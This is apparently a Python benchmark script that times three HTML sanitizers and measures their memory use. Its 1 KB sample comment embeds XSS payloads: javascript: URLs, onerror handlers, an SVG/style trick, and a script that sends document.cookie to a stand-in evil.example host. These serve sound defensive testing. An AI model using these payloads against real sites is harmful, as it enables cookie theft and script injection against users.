"""Sanitize untrusted HTML: fasthtmlparser_pure (parse + sanitize(), pure Python) against nh3 (Python bindings of the
Rust crate ammonia: native code) and bleach (pure Python, on html5lib). From the HTML string to the safe HTML string.
All three get the same allowed tags, attributes and URL schemes (the defaults of sanitize()); nh3 and bleach keep
their own rules for the rest (nh3 drops the content of script and style only;
bleach keeps the text of script). Memory is the peak of what one call allocates as tracemalloc sees it: the Rust
heap of nh3 is not counted, only the strings it gives back. Libraries that are not installed are left out.
Bench-only dependencies:

    pip install nh3 "bleach[css]"
    python bench/bench_sanitize.py            # the tables
    python bench/bench_sanitize.py --check    # every sanitizer keeps the text and drops the scripts
"""

import platform
import sys
import timeit
import tracemalloc
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

import fasthtmlparser_pure as fh  # noqa: E402

try:
    import nh3
except ImportError:
    nh3 = None
try:
    import bleach
    from bleach.css_sanitizer import CSSSanitizer
except ImportError:
    bleach = None

# A user comment of 1 KB with the usual tricks in it (SanitizeBenchmarks.cs of the .NET version).
COMMENT = (
    '<p>Great post! I <b>really</b> liked the part about <a href="https://example.com/foxes" onclick="track()">foxes</a>.</p>'
    '<p style="color: red; background: url(javascript:alert(1))">Here is my <i>own</i> list:</p>'
    '<ul><li>first <img src="x" onerror="alert(1)"></li><li>second <a href="javascript:alert(2)">click</a></li>'
    "<li>third <script>document.location='https://evil.example/?c='+document.cookie</script></li></ul>"
    "<blockquote>Quote from the article: <q>foxes are quick</q> &amp; dogs are lazy &lt;3</blockquote>"
    '<svg><style><img src=x onerror=alert(3)></style></svg><iframe src="https://evil.example"></iframe>'
    '<p>Thanks, <span class="sig" data-user="42">Jane</span><br>PS: <code>&lt;b&gt;</code> is bold.</p>'
    "<table><tr><th>Name</th><th>Score</th></tr><tr><td>Fox</td><td>10</td></tr></table><!-- end -->"
)

DATA = Path(__file__).parent.parent / "testdata"
quotes = (DATA / "quotes" / "page1.html").read_text(encoding="utf-8")
laptops = (DATA / "webscraper" / "laptops.html").read_text(encoding="utf-8")
books = (DATA / "books" / "index.html").read_text(encoding="utf-8")
PAGES = [
    ("comment, 1 KB", COMMENT),
    ("quotes, 11 KB", quotes),
    ("laptops, 38 KB", laptops),
    ("books, 51 KB", books),
    ("books x10, 510 KB", books * 10),
]

TAGS = set(fh.SANITIZE_ALLOWED_TAGS)
ATTRIBUTES = set(fh.SANITIZE_ALLOWED_ATTRIBUTES)
SCHEMES = set(fh.SANITIZE_ALLOWED_SCHEMES)
CSS = set(fh.SANITIZE_ALLOWED_CSS_PROPERTIES)


def fh_sanitize(page):
    return fh.sanitize_html(page)


def nh3_sanitize(page):
    return nh3.clean(page, tags=TAGS, attributes={"*": ATTRIBUTES}, url_schemes=SCHEMES, filter_style_properties=CSS,
                     link_rel=None)


if bleach is not None:
    _bleach = bleach.Cleaner(tags=TAGS, attributes=list(ATTRIBUTES), protocols=SCHEMES, strip=True,
                             strip_comments=True, css_sanitizer=CSSSanitizer(allowed_css_properties=CSS))


def bleach_sanitize(page):
    return _bleach.clean(page)


SANITIZERS = [
    (name, f) for name, f, needs in [
        ("fasthtmlparser_pure", fh_sanitize, fh),
        ("nh3 (Rust ammonia)", nh3_sanitize, nh3),
        ("bleach (html5lib)", bleach_sanitize, bleach),
    ] if needs is not None
]


def check():
    for page_name, page in PAGES[:4]:
        ours = len(fh.html_to_text(fh_sanitize(page)))
        for name, f in SANITIZERS:
            safe = f(page)
            theirs = len(fh.html_to_text(safe))
            # every one keeps the text of the page (bleach keeps the text of scripts and styles too)
            assert ours and theirs >= ours / 2, (page_name, name, ours, theirs)
            lower = safe.lower()
            assert "<script" not in lower and "javascript:" not in lower and "onerror" not in lower, (page_name, name)
    for name, f in SANITIZERS:
        print(f"{name}: {f(COMMENT)[:300]}\n")


def measure(f, page):
    """The time per call of the best of seven rounds, in microseconds (the best: other work on the machine only ever
    makes a round slower)."""
    timer = timeit.Timer(lambda: f(page))
    number, _ = timer.autorange()
    return min(timer.repeat(7, number)) / number * 1e6


def ratio(value, first):
    r = value / first
    return f" ({r:.2f}x)" if r < 1 else f" ({r:.1f}x)" if r < 10 else f" ({r:.0f}x)"


def peak_memory(f, page):
    """The peak of what one call allocates, in KB."""
    f(page)  # caches, imports
    tracemalloc.start()
    try:
        f(page)
        return tracemalloc.get_traced_memory()[1] / 1024
    finally:
        tracemalloc.stop()


def cells(values, unit):
    return " | ".join(f"{v:,.0f} {unit}" + ("" if k == 0 else ratio(v, values[0])) for k, v in enumerate(values))


def main():
    sys.stdout.reconfigure(encoding="utf-8")  # "μs" on a Windows console
    check()
    if "--check" in sys.argv:
        return
    print(f"\nPython {platform.python_version()}, {platform.system()}, {platform.processor()}\n")
    print("| Sanitize | " + " | ".join(n for n, _ in SANITIZERS) + " |")
    print("|---|" + "---:|" * len(SANITIZERS))
    for page_name, page in PAGES:
        print(f"| {page_name} | {cells([measure(f, page) for _, f in SANITIZERS], 'μs')} |")
    print("\n| peak memory (tracemalloc) | " + " | ".join(n for n, _ in SANITIZERS) + " |")
    print("|---|" + "---:|" * len(SANITIZERS))
    for page_name, page in PAGES:
        print(f"| {page_name} | {cells([peak_memory(f, page) for _, f in SANITIZERS], 'KB')} |")


if __name__ == "__main__":
    main()
